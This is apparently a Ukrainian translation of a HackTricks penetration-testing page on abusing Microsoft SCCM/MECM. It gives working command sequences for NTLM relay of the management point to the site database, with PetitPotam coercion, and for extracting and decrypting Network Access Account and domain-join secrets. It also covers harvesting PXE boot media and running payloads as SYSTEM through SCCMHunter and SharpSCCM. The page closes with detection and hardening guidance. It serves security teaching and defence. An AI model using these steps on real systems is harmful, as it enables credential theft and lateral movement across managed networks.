# <span class="translation-source-anchor" id="sccm--mecm-abuse-policy-secrets-and-client-execution"></span>Зловживання SCCM / MECM: секрети політик і виконання на клієнті

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tldr"></span>Коротко
Примусивши **точку керування (MP) System Center Configuration Manager (SCCM)** автентифікуватися через SMB/RPC і **ретранслювавши** цей обліковий запис комп’ютера NTLM до **бази даних сайту (MSSQL)** , ви отримуєте права `smsdbrole_MP` / `smsdbrole_MPUserSvc`.  Ці ролі дають змогу викликати набір збережених процедур, які відкривають доступ до блоків політик **розгортання операційної системи (OSD)** (облікові дані облікового запису мережевого доступу, змінні послідовності завдань тощо).  Блоки закодовані в шістнадцятковому форматі та зашифровані, але їх можна декодувати й розшифрувати за допомогою **PXEthief**, отримавши секрети у відкритому вигляді.<sup>[[2]](#references)</sup>

Загальна схема:
1. Виявити MP і базу даних сайту ↦ неавтентифікована кінцева точка HTTP `/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA`.
2. Запустити `ntlmrelayx.py -t mssql://<SiteDB> -ts -socks`.
3. Примусити MP автентифікуватися за допомогою **PetitPotam**, PrinterBug, DFSCoerce тощо.
4. Підключитися через проксі SOCKS за допомогою `mssqlclient.py -windows-auth` як ретрансльований обліковий запис **<DOMAIN>\\<MP-host>$** .
5. Execute:
   * `use CM_<SiteCode>`
   * `exec MP_GetMachinePolicyAssignments N'<UnknownComputerGUID>',N''`
   * `exec MP_GetPolicyBody N'<PolicyID>',N'<Version>'`   (або `MP_GetPolicyBodyAfterAuthorization`)
6. Видалити мітку BOM `0xFFFE`, `xxd -r -p` → XML  → `python3 pxethief.py 7 <hex>`.

Секрети на кшталт `OSDJoinAccount/OSDJoinPassword`, `NetworkAccessUsername/Password` тощо можна отримати, не взаємодіючи з PXE чи клієнтами.<sup>[[1]](#references)[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-enumerating-unauthenticated-mp-endpoints"></span>1. Перелік неавтентифікованих кінцевих точок MP
Розширення ISAPI MP **GetAuth.dll** надає кілька параметрів, для яких автентифікація не потрібна (якщо тільки сайт не працює лише з PKI):<sup>[[1]](#references)</sup>

| Параметр | Призначення |
|-----------|---------|
| `MPKEYINFORMATIONMEDIA` | Повертає відкритий ключ сертифіката підпису сайту та GUID пристроїв **All Unknown Computers** для *x86* / *x64* . |
| `MPLIST` | Перелічує всі точки керування в сайті. |
| `SITESIGNCERT` | Повертає сертифікат підпису основного сайту (дає змогу визначити сервер сайту без LDAP). |

Отримати GUID, які пізніше використовуватимуться як **clientID** для запитів до бази даних:
```bash
curl http://MP01.contoso.local/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA | xmllint --format -
```

---

## <span class="translation-source-anchor" id="2-relay-the-mp-machine-account-to-mssql"></span>2. Ретрансляція облікового запису комп’ютера MP до MSSQL
```bash
# 1. Start the relay listener (SMB→TDS)                              
ntlmrelayx.py -ts -t mssql://10.10.10.15 -socks -smb2support

# 2. Trigger authentication from the MP (PetitPotam example)
python3 PetitPotam.py 10.10.10.20 10.10.10.99 \
       -u alice -p P@ssw0rd! -d CONTOSO -dc-ip 10.10.10.10
```
Коли спрацює примусова автентифікація, ви маєте побачити щось на кшталт:
```
[*] Authenticating against mssql://10.10.10.15 as CONTOSO/MP01$ SUCCEED
[*] SOCKS: Adding CONTOSO/MP01$@10.10.10.15(1433)
```

---

## <span class="translation-source-anchor" id="3-identify-osd-policies-via-stored-procedures"></span>3. Визначення політик OSD за допомогою збережених процедур
Підключіться через проксі SOCKS (порт 1080 за замовчуванням):<sup>[[1]](#references)</sup>
```bash
proxychains mssqlclient.py CONTOSO/MP01$@10.10.10.15 -windows-auth
```
Перейдіть до бази даних **CM_<SiteCode>** (використовуйте 3-значний код сайту, наприклад `CM_001`).

### <span class="translation-source-anchor" id="31--find-unknown-computer-guids-optional"></span>3.1  Пошук GUID невідомих комп’ютерів (необов’язково)
```sql
USE CM_001;
SELECT SMS_Unique_Identifier0
FROM dbo.UnknownSystem_DISC
WHERE DiscArchKey = 2; -- 2 = x64, 0 = x86
```

### <span class="translation-source-anchor" id="32--list-assigned-policies"></span>3.2  Список призначених політик
```sql
EXEC MP_GetMachinePolicyAssignments N'e9cd8c06-cc50-4b05-a4b2-9c9b5a51bbe7', N'';
```
Кожен рядок містить `PolicyAssignmentID`,`Body` (у шістнадцятковому форматі), `PolicyID`, `PolicyVersion`.

Зверніть увагу на політики:
* **NAAConfig** – облікові дані облікового запису мережевого доступу
* **TS_Sequence** – змінні послідовності завдань (OSDJoinAccount/Password)
* **CollectionSettings** – можуть містити облікові записи для запуску від їхнього імені

### <span class="translation-source-anchor" id="33--retrieve-full-body"></span>3.3  Отримання повного тіла
Якщо у вас уже є `PolicyID` і `PolicyVersion`, вимогу щодо clientID можна обійти за допомогою:
```sql
EXEC MP_GetPolicyBody N'{083afd7a-b0be-4756-a4ce-c31825050325}', N'2.00';
```
> ВАЖЛИВО: у SSMS збільште значення параметра «Максимальна кількість отриманих символів» (>65535), інакше великий двійковий об’єкт буде обрізано.

---

## <span class="translation-source-anchor" id="4-decode--decrypt-the-blob"></span>4. Декодування та розшифрування двійкового об’єкта
```bash
# Remove the UTF-16 BOM, convert from hex → XML
echo 'fffe3c003f0078…' | xxd -r -p > policy.xml

# Decrypt with PXEthief (7 = decrypt attribute value)
python3 pxethief.py 7 $(xmlstarlet sel -t -v "//value/text()" policy.xml)
```
Приклад відновлених секретів:
```
OSDJoinAccount : CONTOSO\\joiner
OSDJoinPassword: SuperSecret2025!
NetworkAccessUsername: CONTOSO\\SCCM_NAA
NetworkAccessPassword: P4ssw0rd123
```

---

## <span class="translation-source-anchor" id="5-relevant-sql-roles--procedures"></span>5. Відповідні ролі SQL і процедури
Після ретрансляції вхід зіставляється з:<sup>[[1]](#references)</sup>
* `smsdbrole_MP`
* `smsdbrole_MPUserSvc`

Ці ролі надають десятки дозволів EXEC; ключові з них, які використовуються в цій атаці:

| Збережена процедура | Призначення |
|------------------|---------|
| `MP_GetMachinePolicyAssignments` | Перелік політик, застосованих до `clientID`. |
| `MP_GetPolicyBody` / `MP_GetPolicyBodyAfterAuthorization` | Повертає повне тіло політики. |
| `MP_GetListOfMPsInSiteOSD` | Повертається шляхом `MPKEYINFORMATIONMEDIA`. |

Повний список можна переглянути за допомогою:
```sql
SELECT pr.name
FROM   sys.database_principals AS dp
JOIN   sys.database_permissions AS pe ON pe.grantee_principal_id = dp.principal_id
JOIN   sys.objects AS pr ON pr.object_id = pe.major_id
WHERE  dp.name IN ('smsdbrole_MP','smsdbrole_MPUserSvc')
  AND  pe.permission_name='EXECUTE';
```

---

## <span class="translation-source-anchor" id="6-pxe-boot-media-harvesting-sharppxe"></span>6. Збирання даних із PXE-носія для завантаження (SharpPXE)
* **Відповідь PXE через UDP/4011**: надішліть запит на завантаження PXE до точки розповсюдження, налаштованої для PXE. Відповідь proxyDHCP розкриває шляхи завантаження, як-от `SMSBoot\\x64\\pxe\\variables.dat` (зашифрована конфігурація) та `SMSBoot\\x64\\pxe\\boot.bcd`, а також необов’язковий зашифрований блок ключа.<sup>[[4]](#references)</sup>
* **Отримання артефактів завантаження через TFTP**: скористайтеся повернутими шляхами, щоб завантажити `variables.dat` через TFTP (без автентифікації). Файл невеликий (кілька КБ) і містить зашифровані змінні носія.
* **Розшифрування або злам**:
  - Якщо відповідь містить ключ розшифрування, передайте його **SharpPXE** , щоб безпосередньо розшифрувати `variables.dat`.
  - Якщо ключ не надано (носій PXE захищений спеціальним паролем), SharpPXE видає хеш **сумісний із Hashcat** `$sccm$aes128$...` для офлайн-злому. Після відновлення пароля розшифруйте файл.
* **Обробка розшифрованого XML**: змінні у відкритому вигляді містять метадані розгортання SCCM (**URL-адресу точки керування**, **код сайту**, GUID носія та інші ідентифікатори). SharpPXE обробляє їх і виводить готову до запуску команду **SharpSCCM** із заповненими параметрами GUID/PFX/сайту для подальшого зловживання.
* **Вимоги**: потрібна лише мережева доступність слухача PXE (UDP/4011) і TFTP; права локального адміністратора не потрібні.

---

## <span class="translation-source-anchor" id="7-sccm-client-execution-for-lateral-movement"></span>7. Виконання на клієнтах SCCM для горизонтального переміщення

Це **зловживання легітимними повноваженнями на розгортання**, а не вразливість SCCM, що не потребує автентифікації: оператор уже повинен мати роль, яка дозволяє розгортати програми або створювати/затверджувати клієнтські сценарії (чи контролювати компонент/обліковий запис із такими правами). У результаті код може виконуватися від імені користувача, який увійшов у систему, або від імені `SYSTEM`, що робить скомпрометовану площину керування SCCM потужним засобом горизонтального переміщення.<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="client-scripts-with-sccmhunter"></span>Клієнтські сценарії за допомогою SCCMHunter

Після підключення до сервера сайту за допомогою [SCCMHunter](https://github.com/garrettfoster13/sccmhunter) визначте ідентифікатор ресурсу SCCM для цілі, перейдіть у її контекст і надішліть сценарій PowerShell. Інструмент може створити, затвердити, виконати тимчасовий сценарій SCCM, отримати його результат і видалити його; на сайтах, де автору заборонено затверджувати власний сценарій, потрібні окремі облікові дані для затвердження.<sup>[[6]](#references)[[7]](#references)</sup>

```bash
python3 sccmhunter.py admin -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ip <SITE_SERVER>
() C:\ >> get_device <TARGET>
() (C:\) >> interact <RESOURCE_ID>
(<RESOURCE_ID>) (C:\) >> script /path/to/payload.ps1
```

Звичайний ланцюжок батьківських процесів на клієнті такий: `CcmExec.exe -> PowerShell.exe`. Якщо сценарій записує дані через `$env:USERPROFILE`, а результат з’являється в `C:\Windows\System32\config\systemprofile`, вибраним контекстом виконання був `SYSTEM`.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="application-deployment-with-sharpsccm"></span>Розгортання програм за допомогою SharpSCCM

[SharpSCCM](https://github.com/Mayyhem/SharpSCCM) може створити для пристрою тимчасову програму/розгортання та виконати команду, локальний шлях або шлях UNC. `-s` вибирає контекст `SYSTEM`; без цього параметра `exec` за замовчуванням використовує контекст користувача, який увійшов у систему. Шлях має бути доступним для вибраної цілі/контексту.<sup>[[5]](#references)[[7]](#references)</sup>

```powershell
SharpSCCM.exe exec -d <TARGET_DEVICE> -p C:\Temp\payload.exe -s
```

Виконання програми має інший ланцюжок батьківських процесів, ніж функція клієнтських сценаріїв. `CcmExec.exe` отримує політику та використовує `CITaskMgr.dll` для надсилання асинхронного локального запиту WMI; процес створює вже запущений `WmiPrvSE.exe`, у якому розміщено постачальник SCCM. Тому засіб виявлення, який перевіряє лише `CcmExec.exe -> PowerShell.exe`, не помітить виконання через розгортання програм.<sup>[[7]](#references)[[8]](#references)</sup>

```text
CcmExec.exe
  -> CITaskMgr.dll
  -> root\CCM\CIModels:CCM_AppDeliveryType.EnforceApp
  -> IWbemServices::ExecMethodAsync

WmiPrvSE.exe
  -> AppProvider.dll -> ScriptHandler.dll -> AppExcnLib.dll
  -> ccmcore.dll!CcmCreateProcessEx / CcmCreateProcessAsUserEx
  -> CreateProcessW / CreateProcessAsUserW
  -> deployed process
```

Запит містить `AppDeliveryTypeId`, `Revision`, `ContentPath`, `ActionType`, `UserSid` і `SessionId`. `AppProvider.dll` зчитує ці вхідні дані, визначає synclet розгортання та переходить до `AppExcnLib.dll!CAppExecutionLibrary_RunCmdAsUser`; потім оболонка SCCM у `ccmcore.dll` створює процес. Це пояснює, чому батьківським процесом корисного навантаження фіксується `WmiPrvSE.exe`, а не `CcmExec.exe`.<sup>[[7]](#references)</sup>

> **Підказка для зворотного інжинірингу:** у 64-бітному виклику COM, декомпільованому як `(**(code **)(*services + 0xc8))(services, ...)`, поділіть зміщення в байтах на розмір покажчика: `0xc8 / 8 = 25`. Зіставлення слота 25 у `IWbemServices` визначає `ExecMethodAsync`, який одразу повертає керування, поки WMI пересилає запит постачальнику.<sup>[[7]](#references)[[8]](#references)</sup>

### <span class="translation-source-anchor" id="hunting-application-and-package-execution"></span>Полювання на виконання програм і пакетів

Пов’язуйте **завантаження модулів зі створенням процесів**, а не покладайтеся лише на назви батьківських процесів. Якщо ввімкнено телеметрію Sysmon Image Load, знайдіть екземпляри `WmiPrvSE.exe`, які завантажують `C:\Windows\CCM\AppProvider.dll`, а потім зіставте `ProcessGuid` цього процесу з подальшими подіями створення процесів, у яких `ParentProcessGuid` збігається з ним. Згрупуйте дочірній образ і командний рядок на всіх кінцевих точках: корисне навантаження, помічене лише на кількох клієнтах, варто пріоритезувати вище за поширений засіб запуску розгортання. Рідкісність — це евристика, а не доказ: легітимні одиничні розгортання трапляються, а зловмисник може розгортати програму широко.<sup>[[7]](#references)</sup>

Під час формування базового профілю враховуйте такі сліпі зони:<sup>[[7]](#references)</sup>

- Програма x86 може породжувати `WmiPrvSE.exe -> C:\Windows\CCM\Ccm32BitLauncher.exe -> application`, а не безпосередній дочірній процес програми.
- Розгортання **пакета** може повністю оминати `WmiPrvSE.exe`: `CcmExec.exe -> Ccm32BitLauncher.exe -> package payload`.
- Розгортання програми може навмисно запускати PowerShell, породжуючи `WmiPrvSE.exe -> PowerShell.exe`; ведення журналу блоків сценаріїв PowerShell (ідентифікатор події `4104`) і надалі корисне для відновлення вмісту сценарію.

На клієнтах збирайте `C:\Windows\CCM\Logs\AppEnforce.log`, щоб отримувати докладні відомості про виконання встановлення/видалення програм. Натомість `execmgr.log` містить записи про пакети й послідовності завдань, тому під час полювання за шляхами розгортання програм і пакетів збирайте обидва журнали.<sup>[[9]](#references)</sup>

---

## <span class="translation-source-anchor" id="8-detection--hardening"></span>8. Виявлення й посилення захисту
1. **Відстежуйте входи MP** — вхід будь-якого облікового запису комп’ютера MP з IP-адреси, яка не належить його хосту, ≈ ознака ретрансляції.<sup>[[1]](#references)</sup>
2. Увімкніть **розширений захист автентифікації (EPA)** для бази даних сайту (`PREVENT-14`).
3. Вимкніть невикористовуваний NTLM, примусово ввімкніть підписування SMB і обмежте RPC (
   ті самі заходи захисту, що застосовуються проти `PetitPotam`/`PrinterBug`).
4. Посильте захист зв’язку між MP ↔ DB за допомогою IPSec / взаємного TLS.
5. **Обмежте доступність PXE** — обмежте брандмауером UDP/4011 і TFTP довіреними VLAN, вимагайте паролі PXE та створюйте сповіщення про завантаження через TFTP файлів `SMSBoot\\*\\pxe\\variables.dat`.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="see-also"></span>Див. також
* Основи ретрансляції NTLM:
  
{{#ref}}
  ../ntlm/README.md
  {{#endref}}

* Зловживання MSSQL і дії після експлуатації:
  
{{#ref}}
  abusing-ad-mssql.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>Джерела
- [1] [Можна поговорити з вашим керівником? Викрадення секретів за допомогою ретрансляції точок керування](https://specterops.io/blog/2025/07/15/id-like-to-speak-to-your-manager-stealing-secrets-with-management-point-relays/)
- [2] [PXEthief](https://github.com/MWR-CyberSec/PXEThief)
- [3] [Misconfiguration Manager – ELEVATE-4 та ELEVATE-5](https://github.com/subat0mik/Misconfiguration-Manager)
- [4] [SharpPXE](https://github.com/leftp/SharpPXE)
- [5] [SharpSCCM](https://github.com/Mayyhem/SharpSCCM)
- [6] [Мисливець SCCM](https://github.com/garrettfoster13/sccmhunter)
- [7] [Викриття виконання програм SCCM](https://specterops.io/blog/2026/09/10/unmasking-sccm-application-execution/)
- [8] [Метод IWbemServices::ExecMethodAsync](https://learn.microsoft.com/en-us/windows/win32/api/wbemcli/nf-wbemcli-iwbemservices-execmethodasync)
- [9] [Посилання на файл журналу — Configuration Manager](https://learn.microsoft.com/en-us/intune/configmgr/core/plan-design/hierarchy/log-files)

{{#include ../../banners/hacktricks-training.md}}
